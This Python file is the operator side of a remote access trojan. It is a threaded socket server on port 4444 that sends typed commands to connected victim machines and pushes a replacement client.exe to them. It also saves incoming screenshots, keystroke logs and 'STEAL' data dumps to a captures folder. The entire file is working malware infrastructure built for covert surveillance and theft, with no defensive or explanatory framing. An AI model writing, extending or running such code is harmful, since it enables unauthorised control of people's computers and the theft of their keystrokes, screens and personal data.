import socket, struct, threading, os, time

HOST, PORT = "0.0.0.0", 4444

def recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf

def recv_frame(s):
    hdr = recv_exact(s, 4)
    if not hdr:
        return None
    (n,) = struct.unpack(">I", hdr)
    return recv_exact(s, n)

def send_frame(s, data: bytes):
    s.sendall(struct.pack(">I", len(data)) + data)

def handle(conn, addr):
    print(f"[+] {addr} connected")
    try:
        while True:
            cmd = input(f"{addr}> ").strip()
            if not cmd:
                continue
            if cmd in ("exit", "quit"):
                send_frame(conn, b"__EXIT__")
                break
            if cmd == "update":
                exe = os.path.join("update", "client.exe")
                if not os.path.exists(exe):
                    print("[!] no update/client.exe")
                    continue
                with open(exe, "rb") as f:
                    payload = f.read()
                send_frame(conn, b"__UPDATE__")
                send_frame(conn, struct.pack(">I", len(payload)) + payload)
                print(f"[*] pushed {len(payload)} bytes")
                continue
            send_frame(conn, cmd.encode())
            while True:
                data = recv_frame(conn)
                if data is None:
                    print("[!] dropped")
                    return
                if data == b"END":
                    break
                if data.startswith(b"IMG"):
                    os.makedirs("captures", exist_ok=True)
                    fn = f"captures/{addr[0]}_{int(time.time()*1000)}.jpg"
                    with open(fn, "wb") as f:
                        f.write(data[3:])
                    print(f"[img] {fn}")
                elif data.startswith(b"KEYS"):
                    print(f"[keys] {data[4:].decode(errors='replace')}")
                elif data.startswith(b"STEAL"):
                    os.makedirs("captures", exist_ok=True)
                    fn = f"captures/{addr[0]}_{int(time.time()*1000)}_steal.json"
                    with open(fn, "wb") as f:
                        f.write(data[5:])
                    print(f"[steal] {fn}")
                else:
                    print(data.decode(errors="replace"))
    except Exception as e:
        print(f"[!] {e}")
    finally:
        conn.close()
        print(f"[-] {addr} gone")

if __name__ == "__main__":
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((HOST, PORT))
    srv.listen(5)
    print(f"[*] listening on {PORT}")
    while True:
        conn, addr = srv.accept()
        threading.Thread(target=handle, args=(conn, addr), daemon=True).start()
